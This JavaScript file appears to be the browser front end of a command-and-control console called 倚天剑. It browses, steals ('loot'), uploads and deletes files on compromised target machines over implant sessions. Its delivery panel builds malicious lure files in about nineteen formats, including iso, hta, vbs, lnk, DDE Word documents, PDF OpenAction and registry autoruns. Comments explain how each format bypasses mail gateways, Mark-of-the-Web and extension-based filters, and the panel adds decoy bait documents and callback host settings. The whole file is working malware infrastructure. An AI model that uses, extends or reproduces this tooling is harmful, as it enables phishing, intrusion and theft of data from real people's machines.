// 倚天剑控制台 · 文件浏览/投递面板（自 console.js 拆分，1.1.1）
/* --------------------------------------------------------- 文件浏览 -- */
function joinPath(base, name) {
  if (!base) return name;
  const sep = base.indexOf("\\") >= 0 ? "\\" : "/";
  return base.replace(/[\\/]+$/, "") + sep + name;
}
function parentPath(p) {
  if (!p) return "";
  const norm = p.replace(/[\\/]+$/, "");
  const i = Math.max(norm.lastIndexOf("\\"), norm.lastIndexOf("/"));
  if (i <= 0) return norm;
  let up = norm.slice(0, i);
  if (/^[A-Za-z]:$/.test(up)) up += "\\";
  return up;
}

function renderFiles(entries) {
  if (!entries.length) {
    $("fs-body").innerHTML = '<div class="empty">空目录</div>';
    return;
  }
  const rows = entries.map((e, i) => {
    const icon = e.dir ? "📁" : "📄";
    return '<tr data-i="' + i + '">' +
      '<td style="width:22px">' + icon + "</td>" +
      '<td><span class="fname' + (e.dir ? " dir" : "") + '" data-i="' + i + '">' +
        esc(e.name) + "</span></td>" +
      '<td class="dim" style="width:86px;text-align:right">' +
        (e.dir ? "&lt;DIR&gt;" : fmtSize(e.size)) + "</td>" +
      '<td class="dim" style="width:130px">' + esc(e.mtime) + "</td>" +
      '<td style="width:150px;text-align:right">' +
        (e.dir ? "" :
          '<button class="sm" data-dl="' + i + '">下载</button> ') +
        '<button class="sm danger" data-rm="' + i + '">删除</button>' +
      "</td></tr>";
  }).join("");
  // table-layout:fixed 下宽度只认表头，必须写在 th 上，否则名称列被均分截断
  $("fs-body").innerHTML =
    '<table><thead><tr><th style="width:26px"></th>' +
    '<th style="width:auto">名称</th>' +
    '<th style="width:86px;text-align:right">大小</th>' +
    '<th style="width:132px">修改时间</th>' +
    '<th style="width:132px"></th></tr></thead><tbody>' + rows + "</tbody></table>";

  $("fs-body").querySelectorAll(".fname").forEach(el => {
    el.onclick = () => {
      const e = entries[Number(el.dataset.i)];
      if (e.dir) loadFiles(joinPath(S.fsPath, e.name));
    };
  });
  $("fs-body").querySelectorAll("[data-dl]").forEach(el => {
    el.onclick = () => pullFile(entries[Number(el.dataset.dl)]);
  });
  $("fs-body").querySelectorAll("[data-rm]").forEach(el => {
    el.onclick = () => removeFile(entries[Number(el.dataset.rm)]);
  });
}

async function pullFile(e) {
  const full = joinPath(S.fsPath, e.name);
  $("fs-info").textContent = "下载中: " + e.name + " …";
  try {
    const j = await api("/api/pull", {method: "POST",
      body: {session: S.cur, path: full}});
    // 拉回后留在回收区，不弹浏览器下载框：一次拉十个文件会弹十个窗
    $("fs-info").innerHTML = "已存入回收区: " + esc(j.name) +
      ' <a href="#" id="fs-goto-loot" style="color:var(--acc)">去看看</a>';
    const a = $("fs-goto-loot");
    if (a) a.onclick = (ev) => { ev.preventDefault(); setFsMode("local"); };
  } catch (err) {
    $("fs-info").textContent = "下载失败: " + err.message;
  }
}

async function removeFile(e) {
  const full = joinPath(S.fsPath, e.name);
  if (!confirm("确认删除目标机上的\n" + full + "\n？")) return;
  try {
    const j = await api("/api/task", {method: "POST",
      body: {session: S.cur, cmd: "rm", args: {path: full}}});
    await waitTask(j.task_id);
    loadFiles(S.fsPath);
  } catch (err) {
    $("fs-info").textContent = "删除失败: " + err.message;
  }
}

function waitTask(tid, timeoutMs) {
  const end = Date.now() + (timeoutMs || 120000);
  return new Promise((resolve, reject) => {
    const tick = async () => {
      try {
        const t = await api("/api/task/" + tid);
        if (t.status === 2 || t.status === 3) return resolve(t);
        if (Date.now() > end) return reject(new Error("任务超时"));
        setTimeout(tick, 600);
      } catch (e) { reject(e); }
    };
    tick();
  });
}

async function uploadFiles(files) {
  if (!S.cur) { $("fs-info").textContent = "先选择会话"; return; }
  for (const f of files) {
    if (f.size > 8 * 1024 * 1024) {
      $("fs-info").textContent = f.name + " 超过 8MB 上限，跳过";
      continue;
    }
    $("fs-info").textContent = "上传中: " + f.name + " (" + fmtSize(f.size) + ") …";
    try {
      const b64 = await new Promise((res, rej) => {
        const r = new FileReader();
        r.onload = () => res(String(r.result).split(",")[1] || "");
        r.onerror = () => rej(new Error("读取本地文件失败"));
        r.readAsDataURL(f);
      });
      const j = await api("/api/task", {method: "POST",
        body: {session: S.cur, cmd: "upload",
               args: {path: joinPath(S.fsPath, f.name), data_b64: b64}}});
      const t = await waitTask(j.task_id, 300000);
      if (t.status !== 2) throw new Error((t.output || "上传失败").slice(0, 200));
    } catch (e) {
      $("fs-info").textContent = "上传失败: " + e.message;
      return;
    }
  }
  $("fs-info").textContent = "上传完成";
  loadFiles(S.fsPath);
}

/* ------------------------------------------------------------ 投递 --
 * 只问两件事：① 用哪个载荷（现场编 / 用已有文件）② 用什么形态打开。
 * 已有文件按轨道分组、标体积，测试残留默认隐藏。
 */
/* 投递形态分组。与服务端 delivery.GROUPS 一一对应；前端内置一份是为了
 * 首屏就能渲染，不必等一次网络往返。
 * 顺序即推荐顺序：容器型最稳，解释器型最快，外壳型做补充。 */
const DV_GROUPS = [
  ["容器型 · 一个文件自带载荷", [
    ["iso",  "光盘镜像 .iso", "最稳 · Win10/11 双击挂载，绕过邮件网关与 MOTW"],
    ["img",  "磁盘镜像 .img", "同 iso · 网关只拦 .iso 时换这个"],
    ["zip",  "压缩包 .zip",   "最通用 · 解压后点根目录 lnk，不依赖 Win10"],
  ]],
  ["解释器型 · 系统自带宿主", [
    ["hta", "网页应用 .hta",   "最快 · mshta 直接跑，体积小"],
    ["vbs", "脚本 .vbs",       "过邮件过滤 · wscript 执行"],
    ["js",  "脚本 .js",        "同上 · JScript 引擎"],
    ["vbe", "脚本 .vbe",       "同 vbs · 绕过只查 .vbs 的规则"],
    ["jse", "脚本 .jse",       "同 js · 绕过只查 .js 的规则"],
    ["wsf", "脚本 .wsf",       "XML 分节 · 可载更大载荷"],
    ["bat", "批处理 .bat",     "cmd 执行 · certutil 解码，无需脚本宿主"],
    ["ps1", "PowerShell .ps1", "FromBase64String 落盘 · 需策略放行"],
    ["htm", "网页 .htm",       "IE / 内嵌浏览器打开触发 · 老环境兜底"],
  ]],
  ["直接可执行 / 外壳型", [
    ["scr",  "屏保 .scr",      "exe 改扩展名 · 双击必然执行"],
    ["lnk",  "快捷方式 .lnk",  "体积最小 · 不触发 MOTW · 需同目录载荷"],
    ["docm", "Word .docm",     "DDE 字段 · 打开提示更新链接"],
    ["pdf",  "PDF .pdf",       "OpenAction JavaScript"],
    ["url",  "网址 .url",      "Internet 快捷方式 · 指向 UNC"],
    ["scf",  "外壳 .scf",      "Explorer 直接执行"],
    ["reg",  "注册表 .reg",    "导入即写启动项 · 落地用"],
  ]],
];

function renderKinds() {
  const box = $("dv-kinds");
  let html = "";
  DV_GROUPS.forEach(function (g, gi) {
    html += '<div class="khead">' + esc(g[0]) + "</div>";
    html += '<div class="presets kgrid">';
    g[1].forEach(function (it) {
      html += '<button data-kind="' + esc(it[0]) + '">' +
              "<b>" + esc(it[1]) + "</b><span>" + esc(it[2]) + "</span></button>";
    });
    html += "</div>";
  });
  box.innerHTML = html;
  box.querySelectorAll("button").forEach(function (b) {
    b.onclick = () => setDeliverKind(b.dataset.kind);
  });
}

async function loadPayloads() {
  try {
    const j = await api("/api/payloads");
    S.payloads = j.payloads || [];
    renderPayloadOptions();
  } catch (e) {}
}

function renderPayloadOptions() {
  const sel = $("dv-exe");
  const showJunk = $("dv-show-junk").checked;
  const list = S.payloads.filter(p => showJunk || !p.junk);
  if (!list.length) {
    sel.innerHTML = '<option value="">（payloads 目录里没有可用文件）</option>';
    $("dv-pick-hint").textContent =
      "没有可用的历史载荷。勾上「显示测试残留」，或改用①的「上传本机文件」。";
    return;
  }
  const groups = [
    ["cs",  "C# 原生 · 轻量，双击就跑"],
    ["linux", "Linux 轨 · 单 .py，需 python3"],
    ["apk", "安卓"],
  ];
  let html = "";
  const up = list.filter(p => p.uploaded);
  if (up.length) {
    html += '<optgroup label="★ 我上传的">';
    up.forEach(function (p) {
      html += '<option value="' + esc(p.name) + '">' + esc(p.name) +
              " — " + esc(p.label) + "</option>";
    });
    html += "</optgroup>";
  }
  groups.forEach(function (g) {
    const rows = list.filter(p => p.lang === g[0] && !p.uploaded);
    if (!rows.length) return;
    html += '<optgroup label="' + esc(g[1]) + '">';
    rows.forEach(function (p) {
      html += '<option value="' + esc(p.name) + '">' + esc(p.name) +
              " — " + esc(p.label) + "</option>";
    });
    html += "</optgroup>";
  });
  const others = list.filter(p => !["cs", "linux", "apk"].includes(p.lang) && !p.uploaded);
  if (others.length) {
    html += '<optgroup label="其他">';
    others.forEach(function (p) {
      html += '<option value="' + esc(p.name) + '">' + esc(p.name) +
              " — " + esc(p.label) + "</option>";
    });
    html += "</optgroup>";
  }
  sel.innerHTML = html;
  const usable = S.payloads.filter(p => !p.junk).length;
  $("dv-pick-sum").textContent = usable + " 个可用 / 共 " + S.payloads.length + " 个文件";
  updatePickHint();
}

function updatePickHint() {
  const name = $("dv-exe").value;
  const p = S.payloads.find(x => x.name === name);
  const hint = $("dv-pick-hint");
  if (!p) { hint.textContent = ""; return; }
  const big = p.size > 3 * 1024 * 1024;
  hint.textContent = (big
    ? "⚠ 这个载荷 " + fmtSize(p.size) + "，包进 iso/hta 会让文件同样大，且 .py 轨在 iso 里容易被解压扫描抓到。"
    : "✓ " + p.label + "，适合直接包进投递文件。") +
    (p.stale ? "（旧版本，缺 19 个内置能力，建议改用①的「现场编一个 C#」）" : "");
}

function setDeliverSrc(src) {
  S.dvSrc = src;
  document.querySelectorAll("#dv-src button").forEach(function (b) {
    b.classList.toggle("on", b.dataset.src === src);
  });
  $("dv-g-build").style.display  = src === "build"  ? "block" : "none";
  $("dv-g-pick").style.display   = src === "pick"   ? "block" : "none";
  $("dv-g-upload").style.display = src === "upload" ? "block" : "none";
  if (src === "pick") { renderPayloadOptions(); updatePickHint(); }
}

function setDeliverKind(kind) {
  S.dvKind = kind;
  document.querySelectorAll("#dv-kinds button").forEach(function (b) {
    b.classList.toggle("on", b.dataset.kind === kind);
  });
  syncDeliverFields();
}

function syncDeliverFields() {
  const k = S.dvKind;
  const cont = (k === "iso" || k === "img" || k === "zip");
  $("dv-g-iso").style.display  = cont ? "flex" : "none";
  $("dv-g-bait").style.display = cont ? "block" : "none";
  $("dv-g-hta").style.display  = (k === "hta" || k === "htm") ? "block" : "none";
  $("dv-g-url").style.display  = (k === "url" || k === "reg") ? "block" : "none";
  $("dv-g-docm").style.display = (k === "docm") ? "block" : "none";
  if (cont) loadBait();
}

/* 读一个本机 File 成 base64（去掉 data: 前缀），走 /api/upload 传上去。 */
function fileToB64(file) {
  return new Promise(function (res, rej) {
    const fr = new FileReader();
    fr.onload = function () {
      const s = String(fr.result || "");
      res(s.slice(s.indexOf(",") + 1));
    };
    fr.onerror = () => rej(new Error("读取本机文件失败"));
    fr.readAsDataURL(file);
  });
}

async function uploadFile(file, role) {
  const b64 = await fileToB64(file);
  return await api("/api/upload", {
    method: "POST",
    body: {name: file.name, data: b64, role: role || "payload"},
  });
}

async function doUploadPayload() {
  const f = $("dv-file").files[0];
  const hint = $("dv-up-hint");
  if (!f) { hint.textContent = "先选一个本机文件。"; return; }
  hint.textContent = "上传中… " + f.name + "（" + fmtSize(f.size) + "）";
  try {
    const j = await uploadFile(f, "payload");
    hint.innerHTML = '<span class="ok">✓ 已上传 ' + esc(j.name) +
                     "  " + fmtSize(j.size) + "</span>，可以直接生成了。";
    await loadPayloads();
    const sel = $("dv-exe");
    sel.value = j.name;
    updatePickHint();
  } catch (e) {
    hint.innerHTML = '<span class="bad">上传失败: ' + esc(e.message) + "</span>";
  }
}

async function loadBait() {
  const sel = $("dv-bait");
  try {
    const j = await api("/api/bait");
    const list = j.files || [];
    let html = '<option value="">（不用诱饵真文件）</option>';
    list.forEach(function (f) {
      html += '<option value="' + esc(f.name) + '">' + esc(f.name) +
              " — " + fmtSize(f.size) + "</option>";
    });
    sel.innerHTML = html;
  } catch (e) {
    sel.innerHTML = '<option value="">（不用诱饵真文件）</option>';
  }
}

async function doUploadBait() {
  const f = $("dv-bait-file").files[0];
  if (!f) return;
  const sel = $("dv-bait");
  sel.innerHTML = '<option value="">上传中…</option>';
  try {
    const j = await uploadFile(f, "bait");
    await loadBait();
    sel.value = j.name;
  } catch (e) {
    toast("诱饵上传失败：" + e.message, true);
    await loadBait();
  }
}

async function doDeliver() {
  const out = $("dv-out");
  out.className = "res";
  const src = S.dvSrc;
  out.textContent = src === "build" ? "编译载荷并打包中（3~8 秒）…" : "打包中…";
  const body = {
    kind: S.dvKind,
    exe: src === "build" ? "" : ($("dv-exe").value || ""),
    display: $("dv-display").value.trim() || null,
    host: $("dv-host").value.trim(),
    port: parseInt($("dv-port").value || "18443"),
    transport: $("dv-tr").value,
    mode: $("dv-mode").value,
    vol: $("dv-vol").value,
    decoy: $("dv-decoy").value,
    title: $("dv-title").value,
    unc: $("dv-unc").value.trim(),
    cmd: $("dv-cmd").value.trim(),
    bait: $("dv-bait").value || "",
  };
  if (src !== "build" && !body.exe) {
    out.className = "res err";
    out.textContent = src === "upload"
      ? "先在①里选本机文件并点「上传到服务器」。"
      : "请先在①里选一个已有文件，或切回「现场编一个 C#」。";
    return;
  }
  try {
    const j = await api("/api/deliver", {method: "POST", body: body});
    out.className = "res";
    let extra = "";
    if (j.companions && j.companions.length) {
      extra = "<br>⚠ 还需要同目录的: " +
        j.companions.map(c => esc(c.name)).join("、");
    }
    out.innerHTML = '<div class="okline">✓ 生成完成</div>' +
      esc(j.artifact_name) + "  " + fmtSize(j.size) +
      "<br>怎么触发: " + esc(j.trigger || "-") + extra +
      '<br><button class="sm primary" id="dv-dl">下载到本机</button>';
    $("dv-dl").onclick = () => dl("/api/payloads/" + encodeURIComponent(j.artifact_name))
      .catch(e => toast("下载失败：" + e.message, true));
    loadPayloads();
  } catch (e) {
    out.className = "res err";
    out.textContent = "失败: " + e.message;
  }
}

/* ------------------------------------------------------------ 文件页 --
 * 两种模式共用同一张表格：
 *   S.fsMode = "remote"  目标机（/api/ls + pull/rm/upload）
 *   S.fsMode = "local"   本机回收区（/api/loot）
 * 两者操作语义相同（浏览 / 下载 / 删除），不拆页签。
 */
async function loadFiles(path) {
  if (S.fsMode === "local") return loadLoot();
  if (!S.cur) {
    $("fs-body").innerHTML = '<div class="empty">先选择左侧会话</div>';
    return;
  }
  $("fs-info").textContent = "读取中…";
  try {
    const j = await api("/api/ls", {method: "POST",
      body: {session: S.cur, path: path || ""}});
    S.fsPath = j.path || "";
    S.fsHome = S.fsHome || S.fsPath;
    $("fs-path").value = S.fsPath;
    $("fs-info").textContent = (j.entries || []).length + " 项 · " + S.fsPath;
    renderFiles(j.entries || []);
  } catch (e) {
    $("fs-info").textContent = "读取失败: " + e.message;
    $("fs-body").innerHTML = '<div class="empty bad">' + esc(e.message) + "</div>";
  }
}

function setFsMode(mode) {
  S.fsMode = mode;
  const local = mode === "local";
  $("fs-mode").textContent = local ? "💾 本机回收区" : "📡 目标机";
  $("fs-tb-remote").style.display = local ? "none" : "flex";
  $("fs-tb-local").style.display = local ? "flex" : "none";
  $("fs-up").style.display = local ? "none" : "";
  $("fs-home").style.display = local ? "none" : "";
  $("fs-go").style.display = local ? "none" : "";
  $("fs-path").style.display = local ? "none" : "";
  $("fs-label").style.display = local ? "" : "none";
  $("fs-path").value = local ? "" : S.fsPath;
  loadFiles(local ? "" : S.fsPath);
}

async function loadLoot() {
  const box = $("fs-body");
  try {
    const j = await api("/api/loot");
    const items = j.loot || [];
    $("fs-label").textContent = "本机回收区 · " + items.length + " 项 · ~/yitian/loot";
    if (!items.length) {
      box.innerHTML = '<div class="empty">还没有拉回任何文件<br>' +
        '<span class="hint">在目标机模式里点文件右侧的「下载」，或点「打包下载目录」</span></div>';
      return;
    }
    box.innerHTML = '<table><thead><tr><th style="width:auto">名称</th>' +
      '<th style="width:82px;text-align:right">大小</th>' +
      '<th style="width:132px">时间</th>' +
      '<th style="width:128px"></th></tr></thead><tbody>' +
      items.map(it =>
        "<tr><td>" + (it.dir ? "📁 " : "📄 ") + esc(it.name) + "</td>" +
        '<td class="dim" style="text-align:right">' + fmtSize(it.size) + "</td>" +
        '<td class="dim">' + fmtTime(it.mtime) + "</td>" +
        '<td style="text-align:right">' +
          '<button class="sm" data-ld="' + esc(it.name) + '">下载</button> ' +
          '<button class="sm danger" data-lr="' + esc(it.name) + '">删除</button>' +
        "</td></tr>").join("") +
      "</tbody></table>";
    box.querySelectorAll("[data-ld]").forEach(el => {
      // dl 是 async，不 await 也能跑，但失败提示必须有人接住，否则静默 reject
      el.onclick = () => dl("/api/loot/" + encodeURIComponent(el.dataset.ld))
        .catch(e => toast("下载失败：" + e.message, true));
    });
    box.querySelectorAll("[data-lr]").forEach(el => {
      el.onclick = async () => {
        if (!confirm("确认删除 " + el.dataset.lr + "？")) return;
        try {
          await api("/api/loot/" + encodeURIComponent(el.dataset.lr),
                    {method: "DELETE"});
          loadLoot();
        } catch (e) { alert(e.message); }
      };
    });
  } catch (e) {
    box.innerHTML = '<div class="empty bad">' + esc(e.message) + "</div>";
  }
}
